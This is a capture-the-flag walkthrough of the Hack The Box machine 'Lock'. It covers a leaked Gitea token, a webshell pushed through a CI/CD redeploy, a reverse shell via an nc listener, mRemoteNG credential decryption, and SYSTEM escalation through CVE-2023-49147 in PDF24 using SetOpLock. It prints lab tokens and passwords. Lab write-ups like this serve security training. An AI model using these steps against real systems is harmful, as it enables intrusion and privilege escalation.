# Lock

> Imported from `/mnt/hgfs/CTF/HTB/Lock.pdf`
> Category: `web`

## Page 1

Lock




Lock
https://app.hackthebox.com/machines/Lock




IP


  10.129.234.64


Host


  lock.htb




Nmap Results




Web Enumeartion
We Visit http://lock.htb/

We check the web server response headers

  curl -I http://lock.htb/


     The HTTP response headers show the server is running ASP.NET




Nothing Interessting there




Gitea Port 3000
Lets Check http://lock.htb:3000 (a Gitea instance is running)




Under Explore there on public repo (dev-scripts)




Just one Python Script and two comments




       Info

     This Python script connects to a Gitea instance using its API and lists all repositories
     owned by the authenticated user. It takes the Gitea domain as a command-line argument,
     ensures the URL has the proper scheme ( https:// ), and uses a personal access token
     stored in the environment variable GITEA_ACCESS_TOKEN for authentication. If successful,
     it retrieves and prints the repository names; otherwise, it shows an error message.



  import requests
  import sys
  import os

  def format_domain(domain):
      if not domain.startswith(('http://', 'https://')):
          domain = 'https://' + domain
      return domain

  def get_repositories(token, domain):
      headers = {
          'Authorization': f'token {token}'
      }
      url = f'{domain}/api/v1/user/repos'
      response = requests.get(url, headers=headers)

        if response.status_code == 200:
            return response.json()
        else:
            raise Exception(f'Failed to retrieve repositories: {response.status_code}')

  def main():
      if len(sys.argv) < 2:
          print("Usage: python script.py <gitea_domain>")
          sys.exit(1)

        gitea_domain = format_domain(sys.argv[1])

        personal_access_token = os.getenv('GITEA_ACCESS_TOKEN')
        if not personal_access_token:
            print("Error: GITEA_ACCESS_TOKEN environment variable not set.")
            sys.exit(1)

        try:
            repos = get_repositories(personal_access_token, gitea_domain)
            print("Repositories:")
            for repo in repos:
                print(f"- {repo['full_name']}")
        except Exception as e:
            print(f"Error: {e}")

  if __name__ == "__main__


We review the Git commit history

  git log


     We see the 2 Comments




Lets check the first commit (to found the access token)

  git show 8b78e6c3024416bce55926faa3f65421a25d6370


     We see the GITEA Acces token




We enumerate repositories using the Gitea access token

  GITEA_ACCESS_TOKEN=43ce39bb0bd6bc489284f2905f033ca467a6362f python3 repos.py
  http://10.129.139.121:3000


     We see there is another REPO




We clone the target repository from Gitea

  git clone
  http://43ce39bb0bd6bc489284f2905f033ca467a6362f@10.129.139.121:3000/ellen.freeman/w
  ebsite.git




Upload Webshell
       Info

     With access to the website’s source code and confirmation that the CI/CD pipeline
     automatically redeploys whenever changes are pushed, I decided to introduce a
     webshell. Since the response headers revealed the server was running ASP.NET , I chose
     an ASPX webshell from GitHub https://github.com/grov/webshell/blob/master/webshell-
     LT.aspx, copied it into the repository ( webshell.aspx ), and confirmed Git was not yet
     tracking it.



       Info

     We gain initial access by abusing the CI/CD pipeline of the target. We clone the website
     repository, add an ASPX webshell , commit and push it back. Since the pipeline
     automatically redeploys on every push, our webshell is published to the live site. By
     browsing to it and executing a PowerShell reverse shell payload, we obtain a remote
     shell on the target system.



We check the repository status

  git status




We stage the webshell for commit

  git add webshell.aspx


We commit the staged webshell

  git commit -m "im a comment"




We push the committed webshell to the remote repository

  git push


We open http://lock.htb/webshell.aspx and see our Webshell




We use a Revshell from https://www.revshells.com/ PowerShell3




We start a Netcat listener for the reverse shell

  rlwrap nc -lvnp 4444


     We got a shell as elllen.freeman




Inside the Shell
We navigate to the Users directory

  cd C:\Users


We list the full directory structure with files

  tree /f .


     The config.xml look interessting




We read the configuration file to extract sensitive data

  type C:\Users\ellen.freeman\Documents\config.xml


     We found a Username and a decoded Password




       Info

     This is an mRemoteNG configuration file ( config.xml ). mRemoteNG is a Windows
     remote connection manager that stores credentials for protocols like RDP, SSH, and VNC.

     In this XML file, we can see a saved RDP connection to the host Lock with the username
     Gale.Dekarios. The password is not stored in plaintext but instead encrypted.

        mRemoteNG uses AES encryption (here with GCM mode) to protect stored
        passwords.
        The critical part is the attribute:

     Password="TYkZkvR2YmVlm2T2jBYTEhPU2VafgW1d9NSdDX+hUYwBePQ/2qKx+57IeOROXhJxA7CczQzr
     1nRm89JulQDWPw=="

     This is the encrypted password.

     To recover the plaintext password, we can use public tools such as mremoteng-decrypt,
     which takes the config.xml (or confCons.xml ) file and decrypts the stored credentials.

     👉 In summary:
        We found a saved RDP connection.
        The username ( Gale.Dekarios ) is stored in cleartext.
        The password is AES-encrypted but can be decrypted with the mremoteng-decrypt
        tool.



We clone the mRemoteNG decryption tool

  git clone https://github.com/kmahyyg/mremoteng-decrypt.git


We decrypt the credentials from the config.xml file

  python3 mremoteng_decrypt.py -rf config.xml




RDP Acess
We generate a Kerberos configuration file for RDP access
(required for xfreerdp3 to work properly)

  nxc smb 10.129.139.121 -u 'Gale.Dekarios' -p 'ty8wnW9qCKDosXo6 ' --generate-krb5-
  file /etc/krb5.conf


We connect to the target via RDP using the decrypted
credentials

  xfreerdp3 /u:'Gale.Dekarios' /p:'ty8wnW9qCKDosXo6' /v:10.129.139.121 /size:1280x720
  /tls:seclevel:0 /cert:ignore


Alternative

  xfreerdp /u:gale.dekarios /p:ty8wnW9qCKDosXo6 /v:10.129.139.121:3389 +clipboard


We got RDP Access




Grab the User Flag 🏁




There is a PDF24 Launcher/Toolbox Installed




Lets Check the Version of the tool
     We have the Version 11.15.1 running




https://creator.pdf24.org/changelog/en.html#v11.15.2




Change the view Settings to show Hidden Folders etc.




at C:\ is a hidden install Directory 📂




       Info

     The privilege escalation relies on CVE-2023-49147, a vulnerability in PDF24 Creator’s
     installer repair function. When executed with msiexec.exe /fa , the installer (running as
     SYSTEM) spawns pdf24-PrinterInstall.exe , which briefly opens a cmd.exe window.
     This binary attempts to write to a log file located at C:\Program
      Files\PDF24\faxPrnInst.log . By creating an oplock (opportunistic lock) on that log file,
     the process hangs, keeping the SYSTEM-level cmd.exe window open long enough to be
     abused for privilege escalation. While the window is exposed, the attacker can interact
     with it and spawn a new shell as SYSTEM. To achieve this, I used SetOpLock.exe from
     Google Project Zero’s symboliclink-testing-tools repository, copied it into the RDP
     session, and executed:

     PS C:\Users\gale.dekarios> .\SetOpLock.exe "C:\Program Files\PDF24\faxPrnInst.log"
     r

     This exploit allowed me to hold open the privileged console and escalate to NT
     AUTHORITY\SYSTEM.

     🔗 References:
        CVE-2023-49147 – PDF24 Creator Privilege Escalation (NVD)
        PDF24 Changelog – fix in version 11.15.2
        Packet Storm Security – PDF24 Privilege Escalation
        Microsoft Docs – Opportunistic Locks



CVE-2023-49147
We download https://github.com/googleprojectzero/symboliclink-
testing-tools/releases (i just drop the .exe to the Remote Desktop)

We create an oplock on the PDF24 log file for read access

  .\SetOpLock.exe "C:\Program Files\PDF24\faxPrnInst.log" r


     The file is now locked and cannot be accessed




We open the pdf24-creator File and start Repair




Here it doesn’t matter what we choose




Right-click the top bar and select Properties




The next dialog shows the configuration for cmd.exe, and we click the
link for “legacy console mode




We open with Firefox




Its open Firefox we Press STRG+O




                                                1/2

## Page 2

Lock




We enter cmd.exe and Push Enter




We Gain a Shell with NT/SYSTEM Rights 💪




Root Flag 🏁💀
We read the root flag from the Administrator’s desktop

 type C:\Users\Administrator\Desktop\root.txt




    Info

  Short Summary
  The privilege escalation relies on CVE-2023-49147 in PDF24 Creator. During the repair
  process triggered with msiexec.exe , the installer runs pdf24-PrinterInstall.exe as
  SYSTEM, which briefly spawns a cmd.exe window and attempts to write to the log file
   C:\Program Files\PDF24\faxPrnInst.log .
  By placing an oplock on that file, we block access, causing the process to hang and
  leaving the SYSTEM-level cmd.exe window open. This exposed console can then be
  abused to execute commands, giving us a full shell as NT AUTHORITY\SYSTEM




                                            2/2
